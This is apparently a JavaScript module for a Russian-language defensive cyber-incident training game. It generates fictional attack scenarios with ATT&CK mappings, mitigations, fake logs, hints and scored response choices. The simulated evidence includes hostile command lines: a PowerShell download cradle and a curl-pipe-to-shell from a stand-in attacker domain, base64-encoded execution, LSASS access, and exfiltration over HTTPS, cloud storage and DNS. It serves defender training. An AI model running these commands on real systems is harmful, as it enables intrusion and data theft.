/* ===== Сценарии: один конструктор собирает улики, логи, файлы и страницы из параметров ===== */
export const VECTORS={
 phish:{name:'Фишинговое письмо с вложением',tech:['T1566.001','T1204.002'],os:'win'},
 rdp:{name:'Подбор пароля к удалённому доступу (RDP)',tech:['T1133','T1110.001'],os:'win'},
 web:{name:'Уязвимость веб-приложения',tech:['T1190','T1505.003'],os:'nix'}};
export const PERSIST={runkey:{t:'T1547.001',os:'win'},task:{t:'T1053.005',os:'win'},service:{t:'T1543.003',os:'win'},cron:{t:'T1053.003',os:'nix'},systemd:{t:'T1543.002',os:'nix'}};
export const EXFIL={https:{t:'T1041',name:'По каналу управления (HTTPS на C2)'},cloud:{t:'T1567.002',name:'В стороннее облачное хранилище'},dns:{t:'T1048.003',name:'Через DNS-запросы'}};
export const TACTICS=['Initial Access','Execution','Persistence','Credential Access','Lateral Movement','Collection','Command and Control','Exfiltration','Impact'];
export const TECH={
 'T1566.001':['Initial Access','Spearphishing Attachment','Фильтрация вложений, запрет макросов из интернета, обучение сотрудников'],
 'T1133':['Initial Access','External Remote Services','Закрыть RDP из интернета, доступ только через VPN с MFA'],
 'T1190':['Initial Access','Exploit Public-Facing Application','Своевременные патчи, WAF, проверка загружаемых файлов'],
 'T1195':['Initial Access','Supply Chain Compromise','Контроль поставщиков и целостности обновлений'],
 'T1204.002':['Execution','User Execution: Malicious File','Application control, запуск документов в защищённом режиме'],
 'T1059.001':['Execution','PowerShell','Логирование ScriptBlock, Constrained Language Mode'],
 'T1059.004':['Execution','Unix Shell','Запрет запуска shell от имени веб-сервера'],
 'T1505.003':['Persistence','Web Shell','Контроль целостности веб-каталога, запрет исполнения в uploads'],
 'T1547.001':['Persistence','Registry Run Keys','Мониторинг ключей автозапуска'],
 'T1053.005':['Persistence','Scheduled Task','Аудит создания задач планировщика (событие 4698)'],
 'T1543.003':['Persistence','Windows Service','Аудит установки служб (событие 7045)'],
 'T1053.003':['Persistence','Cron','Контроль изменений crontab'],
 'T1543.002':['Persistence','Systemd Service','Контроль unit-файлов systemd'],
 'T1110.001':['Credential Access','Password Guessing','Блокировка после неудачных попыток, MFA'],
 'T1003.001':['Credential Access','LSASS Memory','Credential Guard, LSA Protection'],
 'T1552.001':['Credential Access','Credentials In Files','Хранить секреты в хранилище секретов, а не в конфигах'],
 'T1056.001':['Credential Access','Keylogging','EDR, контроль драйверов и хуков'],
 'T1021.001':['Lateral Movement','Remote Desktop Protocol','Сегментация, запрет RDP для сервисных учёток'],
 'T1021.004':['Lateral Movement','SSH','Ключи вместо паролей, ограничение источников'],
 'T1560.001':['Collection','Archive via Utility','Алерты на архиваторы на серверах, DLP'],
 'T1114':['Collection','Email Collection','Аудит доступа к почтовым ящикам'],
 'T1008':['Command and Control','Fallback Channels','Фильтрация исходящего трафика по белому списку'],
 'T1071.001':['Command and Control','Web Protocols','Инспекция прокси, репутация доменов'],
 'T1041':['Exfiltration','Exfiltration Over C2 Channel','Лимиты и алерты на объём исходящих данных'],
 'T1567.002':['Exfiltration','Exfiltration to Cloud Storage','Разрешать только корпоративные облака'],
 'T1048.003':['Exfiltration','Exfiltration Over Unencrypted Non-C2 Protocol','Анализ DNS: длинные имена, частота запросов'],
 'T1486':['Impact','Data Encrypted for Impact','Офлайн-резервные копии'],
 'T1498':['Impact','Network Denial of Service','Защита от DDoS']};

export const CASES=[
 {key:'night',title:'Ночная бухгалтерия',level:'Новичок',vector:'phish',persist:'runkey',exfil:'https',company:'ООО «Северный Вектор»',domain:'sever-vektor.example',bad:'sever-vektar.example',victim:'Ольга Лаптева',login:'o.lapteva',role:'бухгалтер',data:'финансовая отчётность и реквизиты клиентов',
  brief:'03:12. Мониторинг заметил необычный исходящий трафик из бухгалтерии, хотя в офисе никого нет. Дежурный аналитик — вы. Выясните, как злоумышленник вошёл, что он сделал и что унёс.',subject:'Акт сверки за квартал — срочно',body:'Ольга, добрый день!\n\nВо вложении акт сверки. Есть расхождения, подтвердите сегодня до 18:00, иначе заблокируем отгрузку. Если документ открывается пустым, нажмите «Включить содержимое».\n\nС уважением, отдел расчётов'},
 {key:'door',title:'Открытая дверь',level:'Аналитик',vector:'rdp',persist:'task',exfil:'cloud',company:'Клиника «Медлайн»',domain:'medline.example',bad:'win-telemetry.example',victim:'Тимур Сафин',login:'t.safin',role:'системный администратор',data:'карты пациентов',
  brief:'Понедельник, утро. Регистратура жалуется: ночью кто-то работал под учётной записью администратора. Администратор уверяет, что спал. Разберитесь, кто заходил и куда делись данные.'},
 {key:'portal',title:'Дырявый портал',level:'Эксперт',vector:'web',persist:'cron',exfil:'dns',company:'Интернет-магазин «Кедр»',domain:'kedr-shop.example',bad:'cdn-metrics.example',victim:'Анна Белова',login:'a.belova',role:'веб-разработчик',data:'база покупателей',
  brief:'DNS-сервер генерирует тысячи странных запросов с веб-сервера. Разработчик говорит, что «ничего не менял». Найдите точку входа и канал утечки.'}];

export const hashStr=s=>{let h=2166136261;for(const c of s){h^=c.codePointAt(0);h=Math.imul(h,16777619)}return h>>>0};
export const fakeSha=s=>{let o='';for(let i=0;i<8;i++)o+=hashStr(s+i).toString(16).padStart(8,'0');return o};
const b64=s=>btoa(String.fromCharCode(...new TextEncoder().encode(s)));

export function buildScenario(p){
 const h=hashStr(p.title+p.bad), V=VECTORS[p.vector], win=V.os==='win';
 const c2='203.0.113.'+(20+h%200), atk='198.51.100.'+(10+(h>>>8)%220), atk2='198.51.100.'+(10+((h>>>8)+57)%220), c2b='192.0.2.'+(30+h%180);
 const ws=win?(p.vector==='rdp'?'WS-ADM-02':'WS-ACC-07'):'web-01', srv=win?'SRV-FILES-01':'db-01', svc=win?'svc_backup':'deploy', bad2='sync-'+p.bad;
 const cloud='dropbox-share.example', home=`/evidence/${ws}`, sh=`/evidence/${srv}`;
 const payload=win?`IEX (New-Object Net.WebClient).DownloadString('hxxp://${p.bad}/u.ps1')`:`curl -s hxxp://${p.bad}/x.sh | sh`;
 const enc=b64(payload);
 const drop={runkey:'C:\\Users\\Public\\odsync.exe',task:'C:\\ProgramData\\upd\\winupd.exe',service:'C:\\Windows\\Temp\\hlpsvc.exe',cron:'/tmp/.cache/kworkerd',systemd:'/usr/local/lib/.netd'}[p.persist];
 const dropName=drop.split(/[\\/]/).pop();
 const persistLine={runkey:`Registry set: HKCU\\...\\CurrentVersion\\Run "OneDriveSync" = ${drop}`,task:`Event 4698: создана задача "WindowsUpdateCheck" → ${drop}, каждые 30 мин`,service:`Event 7045: установлена служба "HelpSvc", ImagePath=${drop}`,cron:`crontab (www-data) изменён: */10 * * * * ${drop}`,systemd:`systemd: новый unit netd.service, ExecStart=${drop}`}[p.persist];
 const arch=win?'C:\\ProgramData\\bk\\q4.7z':'/var/tmp/.d/dump.tar.gz', archName=arch.split(/[\\/]/).pop();
 const exTarget={https:`${p.bad} (${c2})`,cloud:`${cloud} (чужой аккаунт)`,dns:`*.t.${p.bad} (DNS)`}[p.exfil];
 const R=(id,t,host,msg,ev,why,cond)=>({id,t,host,msg,ev,why,cond});
 const gate={phish:{name:'Почтовый шлюз',rows:[
   R('g1','08:41','mail-gw',`ACCEPT from=news@vendor-updates.example to=info@${p.domain} subj="Дайджест" spf=pass attach=none`,0,'Обычная рассылка: SPF пройден, вложений нет.'),
   R('g2','09:02','mail-gw',`ACCEPT from=hr@${p.domain} to=all@${p.domain} subj="График отпусков" spf=pass attach=vacation.xlsx`,0,'Внутренний отправитель с корректным SPF.'),
   R('g3','11:17','mail-gw',`ACCEPT from=billing@${p.bad} to=${p.login}@${p.domain} spf=softfail attach=akt_sverki.docm`,'entry'),
   R('g4','12:30','mail-gw',`REJECT from=promo@lottery.example to=${p.login}@${p.domain} reason=spam`,0,'Письмо отклонено и до пользователя не дошло.')]},
  rdp:{name:'Аутентификация RDP',rows:[
   R('g1','08:55',ws,`4624 Logon OK user=${p.login} src=10.10.4.15 type=10`,0,'Внутренний адрес в рабочее время.'),
   R('g2','23:40',ws,`4625 Logon FAIL user=administrator src=${atk} (×412 за 6 мин)`,0,'Это попытки перебора, но они неудачные. Ищите, когда перебор сработал.'),
   R('g3','23:52',ws,`4625 Logon FAIL user=${p.login} src=${atk} (×87)`,0,'Перебор продолжается, вход ещё не получен.'),
   R('g4','23:58',ws,`4624 Logon OK user=${p.login} src=${atk} type=10 (RDP из интернета)`,'entry'),
   R('g5','00:03','WS-REG-01',`4625 Logon FAIL user=registry src=10.10.2.8 (×2)`,0,'Два промаха пароля с внутреннего адреса — обычная опечатка.')]},
  web:{name:'Веб-сервер access.log',rows:[
   R('g1','21:10',ws,`GET /catalog?page=2 200 ip=10.10.0.31 ua=Mozilla`,0,'Обычный просмотр каталога.'),
   R('g2','21:34',ws,`GET /wp-admin 404 ip=192.0.2.9 ua=scanner (×60)`,0,'Фоновое сканирование: все ответы 404.'),
   R('g3','22:06',ws,`POST /api/avatar/upload 200 ip=${atk} file="a.php.jpg" → /uploads/img_cache.php`,'entry'),
   R('g4','22:20',ws,`GET /health 200 ip=10.10.0.2 ua=monitoring`,0,'Проверка доступности от мониторинга.')]}}[p.vector];
 const edrExec=win?`Process: ${p.vector==='phish'?'WINWORD.EXE':'explorer.exe'} → powershell.exe -nop -w hidden -enc ${enc}`:`Process: php-fpm(www-data) → sh -c "echo ${enc} | base64 -d | sh" (запрос /uploads/img_cache.php)`;
 const edr={name:'EDR: процессы',rows:[
   R('e1','09:15',ws,win?'Process: services.exe → svchost.exe -k netsvcs (подпись Microsoft)':'Process: cron(root) → /usr/sbin/logrotate',0,'Штатный системный процесс.'),
   R('e2','23:59',ws,edrExec,'exec'),
   R('e3','00:04',ws,persistLine,'persist'),
   R('e4','00:10',ws,win?'Process: chrome.exe → GoogleUpdate.exe (подпись Google)':'Process: apt(root) → unattended-upgrade',0,'Обычное обновление ПО.'),
   R('e5','00:19',ws,win?`ProcessAccess: ${dropName} → lsass.exe GrantedAccess=0x1010`:`Process: sh(www-data) → cat /var/www/app/config.php  (внутри пароль пользователя ${svc})`,'cred'),
   R('e6','00:25',ws,win?'ProcessAccess: MsMpEng.exe → lsass.exe (антивирус)':'Process: backup(root) → tar /etc (плановая копия)',0,'Легитимная работа защитного/резервного ПО.')]};
 const net={name:'Сеть: прокси, DNS, фаервол',rows:[
   R('n1','23:00','proxy',`CONNECT updates.vendor.example:443 src=${ws} out=48KB`,0,'Маленький объём, известный поставщик.'),
   R('n2','00:00','proxy',`GET hxxp://${p.bad}/${win?'u.ps1':'x.sh'} src=${ws} 200`,0,'Это загрузка инструмента, часть той же атаки, но не вынос данных. Пригодится для OSINT.'),
   R('n3','00:30','fw',`ALLOW ${ws} → ${c2}:443 каждые 60с (beacon)`,0,'Это «маячок» канала управления. Проверьте адрес в OSINT, а для утечки ищите объём.'),
   R('n4','01:00','fw',`ALLOW SRV-BACKUP → backup.${p.domain}:443 out=38GB (расписание ежедневно 01:00)`,0,'Ложный след: плановый бэкап на корпоративный домен.'),
   R('n5','02:47',p.exfil==='dns'?'dns':'proxy',{https:`POST hxxp://${p.bad}/upload src=${srv} out=2.3GB dst=${c2}`,cloud:`PUT https://${cloud}/u/x91k/${archName} src=${srv} out=2.3GB`,dns:`TXT-запросы <base32-данные>.t.${p.bad} src=${srv}: 48 000 за 20 мин`}[p.exfil],'exfil'),
   R('n6','03:05','proxy',`GET video.example src=WS-REG-01 out=2MB in=900MB`,0,'Много входящего, но не исходящего: кто-то смотрел видео.'),
   R('n7','03:20','fw',`ALLOW ${ws} → ${c2b}:8443 новый канал, домен ${bad2}`,'fallback',0,s=>s.dec.d1==='observe')]};
 const server={name:`Сервер ${srv}`,rows:[
   R('s1','01:00',srv,`Logon OK user=svc_monitor src=10.10.0.2`,0,'Сервисная учётка мониторинга с обычного адреса.'),
   R('s2','01:42',srv,win?`4624 Logon type=10 user=${svc} src=${ws} (интерактивный RDP сервисной учёткой)`:`sshd: Accepted password for ${svc} from ${ws}`,'lateral'),
   R('s3','01:55',srv,win?`Process: 7z.exe a -p -mhe=on ${arch} D:\\Shares\\*`:`Process: tar czf ${arch} /var/lib/postgresql/dumps`,'collect'),
   R('s4','02:10',srv,win?'Event 4672: администратор d.orlov, плановое окно обслуживания (заявка #218)':'sudo: d.orlov : apt upgrade (заявка #218)',0,'Согласованные работы по заявке.'),
   R('s5','04:12',srv,`Logon OK user=${svc} src=${atk2} через VPN — повторный вход с нового адреса`,0,'Атакующий вернулся: это следствие вашего решения. Первичное перемещение было раньше.',s=>s.dec.d2&&s.dec.d2!=='reset')]};
 const sources=[{id:'gate',...gate,need:null},{id:'edr',...edr,need:'entry'},{id:'net',...net,need:'exec'},{id:'srv',...server,need:'cred'}];

 const ev={
  entry:{t:V.tech[0],title:'Точка входа',text:{phish:`Письмо от ${p.bad} с вложением akt_sverki.docm`,rdp:`Успешный RDP-вход ${p.login} с ${atk} после перебора`,web:'Загрузка web shell через форму аватара'}[p.vector],
    hints:['С чего всё началось? Откройте первый журнал'+(p.vector==='phish'?' или почту.':'.'),p.vector==='phish'?'Сравните домен отправителя с доменом компании по буквам.':p.vector==='rdp'?'Неудачные входы — ещё не взлом. Найдите первый успешный с того же адреса.':'Ищите POST-запрос, после которого на сервере появился новый .php.',`Журнал «${gate.name}»: отметьте строку ${p.vector==='phish'?'от billing@'+p.bad:p.vector==='rdp'?'4624 с внешнего адреса':'с upload'}.`]},
  exec:{t:win?'T1059.001':'T1059.004',title:'Выполнение кода',text:`Скрытый запуск команды, загружающей скрипт с ${p.bad}`,
    hints:['Что запустилось на хосте после входа? Смотрите EDR.','Длинная строка из букв и цифр — это Base64. Декодируйте её в терминале.',`Терминал: base64 -d ${home}/encoded.txt`]},
  intel:{t:null,title:'Инфраструктура атакующего',text:`${p.bad} → ${c2}: домен зарегистрирован несколько дней назад`,
    hints:['Узнайте, что за домен фигурирует в команде.','Пригодятся whois и сервис репутации в браузере.',`Терминал: whois ${p.bad}`]},
  persist:{t:PERSIST[p.persist].t,title:'Закрепление',text:persistLine,
    hints:['Как атакующий переживёт перезагрузку?',win?'Проверьте autoruns и EDR на изменения автозапуска.':'Проверьте crontab -l, systemctl и EDR.',`Терминал: strings ${home}/${dropName}`]},
  cred:{t:win?'T1003.001':'T1552.001',title:'Кража учётных данных',text:win?'Подозрительный процесс читал память LSASS':`Прочитан config.php с паролем ${svc}`,
    hints:['Чтобы идти дальше, нужны чужие пароли.',win?'Кто обращается к lsass.exe? Не всякий такой доступ вредоносен.':'Какие файлы с секретами читал веб-пользователь?',`EDR, строка 00:19${win?' (или команда memdump)':''}.`]},
  lateral:{t:win?'T1021.001':'T1021.004',title:'Перемещение по сети',text:`${svc} вошёл на ${srv} с ${ws}`,
    hints:['Украденный пароль где-то использовали.',`Открылся журнал сервера ${srv}.`,`Найдите вход ${svc} с ${ws}.`]},
  collect:{t:'T1560.001',title:'Сбор и архивирование',text:`Архив ${arch}: ${p.data}`,
    hints:['Перед выносом данные обычно упаковывают.',`Посмотрите процессы на ${srv} или подключитесь: ssh ${srv}`,`ssh ${srv}, затем strings ${sh}/${archName}`]},
  exfil:{t:EXFIL[p.exfil].t,title:'Вынос данных',text:`Отправка данных: ${exTarget}`,
    hints:['Куда уехал архив? Смотрите сетевой журнал.','Большой объём — не всегда кража. Сверьте назначение и расписание.','Сеть, строка 02:47.']},
  mem:{t:null,title:'Дамп памяти',bonus:true,text:'В памяти найдены следы инжекта и адрес C2'},
  fallback:{t:'T1008',title:'Резервный канал',bonus:true,text:`Второй C2: ${bad2} (${c2b})`}};

 const files={
  '/home/analyst/README.txt':`Рабочая станция аналитика.\nАртефакты хоста: ${home}\nКоманды: help. Подсказки: hint.\nАдреса в артефактах обезврежены (hxxp).`,
  [home+'/encoded.txt']:enc,
  [home+(win?'/ps_history.txt':'/bash_history')]:win?`Get-Process\nwhoami /all\npowershell -nop -w hidden -enc <см. encoded.txt>\nnet group "domain admins" /domain`:`id\nuname -a\necho <см. encoded.txt> | base64 -d | sh\nls /var/www/app`,
  [home+'/'+dropName]:`\x7fELF/MZ (бинарный файл — используйте strings, sha256sum)`,
  [home+(win?'/chrome_update.exe':'/logrotate')]:'(бинарный файл)'};
 const strings={[home+'/'+dropName]:`!This program connects home\nUser-Agent: Mozilla/4.0 (compat)\nhxxps://${p.bad}/gate\n${c2}\nbeacon_interval=60`,[home+(win?'/chrome_update.exe':'/logrotate')]:win?'Google LLC\nCopyright Google\nhttps://update.googleapis.com':'logrotate 3.x\n/etc/logrotate.conf',[sh+'/'+archName]:(p.vector==='rdp'?'patients_2026.csv\ncards/diagnoses.db':p.vector==='web'?'customers.sql\norders.sql':'finance/report_q3.xlsx\nclients/requisites.csv')+`\n[архив защищён паролем; список файлов: ${p.data}]`};
 const serverFiles={[sh+'/'+archName]:'(архив — используйте strings)',[sh+'/auth.log']:server.rows.filter(r=>!r.cond).map(r=>r.t+' '+r.msg).join('\n')};

 const staff=[[p.victim,p.role,p.login],['Денис Орлов','ведущий инженер, обслуживает серверы','d.orlov'],['Мария Ким','руководитель отдела','m.kim']];
 const answers={vector:p.vector,host:ws,account:svc,c2:p.bad,channel:p.exfil,target:srv};
 const techniques=[...V.tech,ev.exec.t,PERSIST[p.persist].t,ev.cred.t,ev.lateral.t,'T1560.001',EXFIL[p.exfil].t].filter((x,i,a)=>a.indexOf(x)===i);
 const pool=Object.keys(TECH).filter(k=>!techniques.includes(k)&&k!=='T1008'&&k!=='T1071.001');
 pool.sort((a,b)=>hashStr(a+p.title)-hashStr(b+p.title));
 const options=[...techniques,...pool.slice(0,8)].sort((a,b)=>TACTICS.indexOf(TECH[a][0])-TACTICS.indexOf(TECH[b][0])||a.localeCompare(b));
 return {p,win,ws,srv,svc,c2,c2b,atk,atk2,bad2,cloud,home,sh,enc,payload,drop,dropName,archName,sources,ev,files,strings,serverFiles,staff,answers,techniques,options};
}

export const DECISIONS={
 d1:{after:'exec',title:'На хосте выполняется чужой код',text:s=>`${s.ws} прямо сейчас под управлением атакующего. Что делаем?`,opts:[
  {id:'isolate',name:'Сетевая изоляция через EDR',note:'Хост включён, но отрезан от сети.',dmg:0,score:10,out:'Хост изолирован. Память и процессы сохранены для анализа.'},
  {id:'poweroff',name:'Выдернуть питание',note:'Быстро и радикально.',dmg:8,score:5,out:'Хост выключен. Оперативная память потеряна: memdump больше недоступен.'},
  {id:'observe',name:'Наблюдать скрытно',note:'Соберём больше сведений, но атака продолжится.',dmg:25,score:3,out:'Вы наблюдаете. В сетевом журнале появилась новая активность, а объём ущерба растёт.'}]},
 d2:{after:'lateral',title:'Атакующий добрался до сервера',text:s=>`Учётная запись ${s.svc} скомпрометирована. Ваши действия?`,opts:[
  {id:'reset',name:'Отключить учётку, сменить пароль, завершить сессии',note:'Возможна пауза в резервном копировании.',dmg:0,score:10,out:'Доступ отозван. Атакующий потерял учётную запись.'},
  {id:'blockip',name:'Заблокировать только IP атакующего',note:'Бизнес-процессы не затронуты.',dmg:20,score:3,out:'Через два часа атакующий вернулся с другого адреса под той же учёткой.'},
  {id:'wait',name:'Дождаться утра и согласовать',note:'Без риска что-то сломать ночью.',dmg:30,score:0,out:'Пока вы ждали, атакующий вернулся и продолжил работу.'}]},
 d3:{after:'exfil',title:'Данные уходят наружу',text:s=>`Зафиксирован вынос данных. Последний ход.`,opts:[
  {id:'block',name:'Заблокировать канал, снять образы, уведомить ответственных',note:'Юристы, руководство, регулятор по процедуре.',dmg:0,score:10,out:'Канал перекрыт, доказательства сохранены, уведомления отправлены.'},
  {id:'reimage',name:'Немедленно переустановить сервер',note:'Чистая система уже через час.',dmg:6,score:3,out:'Сервер переустановлен. Файлы на нём уничтожены: остались только журналы SIEM.'},
  {id:'negotiate',name:'Написать атакующему и попросить удалить данные',note:'Вдруг согласится.',dmg:25,score:0,out:'Атакующий понял, что раскрыт, потребовал выкуп и ускорил выгрузку.'}]}};

/* случайный сценарий без ИИ */
export function randomParams(){
 const r=a=>a[Math.floor(Math.random()*a.length)];
 const co=r([['Логистика «Маршрут»','marshrut'],['Школа «Горизонт»','gorizont'],['Завод «Уралпривод»','uralprivod'],['Агентство «Полюс»','polyus'],['Банк «Опора»','opora-bank']]);
 const vector=r(['phish','rdp','web']),win=VECTORS[vector].os==='win';
 const who=r([['Илья Громов','i.gromov','менеджер'],['Елена Юсупова','e.yusupova','экономист'],['Рустам Ахметов','r.ahmetov','инженер'],['Дарья Нестерова','d.nesterova','администратор']]);
 const names=['Тихий гость','Полуночный курьер','Чужой ключ','Эхо в сети','Третья смена','Холодный след'];
 return {key:'rnd'+Date.now(),title:r(names),level:'Случайный',vector,persist:r(win?['runkey','task','service']:['cron','systemd']),exfil:r(['https','cloud','dns']),company:co[0],domain:co[1]+'.example',bad:r(['cdn-','secure-','update-','api-'])+r([co[1],'metrics','telemetry'])+'-'+Math.floor(Math.random()*90+10)+'.example',victim:who[0],login:who[1],role:who[2],data:r(['персональные данные клиентов','проектная документация','договоры и счета']),
  brief:`Служба мониторинга компании ${co[0]} подняла тревогу: ночная активность, которой не должно быть. Восстановите цепочку атаки и вынесите вердикт.`,subject:'Документы на подпись',body:'Добрый день! Направляю документы на подпись. Откройте вложение и включите содержимое.\n\nСпасибо.'};
}

export function aiPrompt(theme){return `Придумай сюжет вымышленного учебного киберинцидента для игры по защите. Тема от игрока: "${String(theme||'').slice(0,200)||'на твой выбор'}". Все организации и люди вымышлены. Ответь только JSON-объектом с полями: title (до 30 символов), company, domainSlug (латиница и дефис), badSlug (похожий на легитимный домен атакующего, латиница и дефис), victim (имя и фамилия), login (латиницей, формат i.ivanov), role, data (что украли, до 60 символов), brief (завязка, 2-3 предложения, не раскрывай способ атаки, домен и канал утечки), subject (тема фишингового письма), body (текст письма без ссылок, до 400 символов), vector ("phish"|"rdp"|"web"), persist (для phish и rdp: "runkey"|"task"|"service"; для web: "cron"|"systemd"), exfil ("https"|"cloud"|"dns").`}

/* всё, что пришло от модели, проверяется и обрезается */
export function sanitizeParams(o){
 o=o&&typeof o==='object'?o:{};
 const str=(v,n,d)=>typeof v==='string'&&v.trim()?v.trim().slice(0,n):d;
 const slug=(v,d)=>String(v||'').toLowerCase().replace(/\.example$/,'').replace(/[^a-z0-9-]/g,'').slice(0,30)||d;
 const b=randomParams(),vector=Object.hasOwn(VECTORS,o.vector)?o.vector:b.vector,os=VECTORS[vector].os;
 const domain=slug(o.domainSlug,'company')+'.example';let bad=slug(o.badSlug,'cdn-update')+'.example';if(bad===domain)bad='secure-'+bad;
 return {...b,key:'ai'+Date.now(),level:'ИИ-сценарий',vector,persist:Object.hasOwn(PERSIST,o.persist)&&PERSIST[o.persist].os===os?o.persist:(os==='win'?'task':'cron'),exfil:Object.hasOwn(EXFIL,o.exfil)?o.exfil:'https',title:str(o.title,40,b.title),company:str(o.company,60,b.company),domain,bad,victim:str(o.victim,40,b.victim),login:String(o.login||'').toLowerCase().replace(/[^a-z0-9._-]/g,'').slice(0,24)||b.login,role:str(o.role,50,b.role),data:str(o.data,80,b.data),brief:str(o.brief,500,b.brief),subject:str(o.subject,100,b.subject),body:str(o.body,600,b.body)};
}
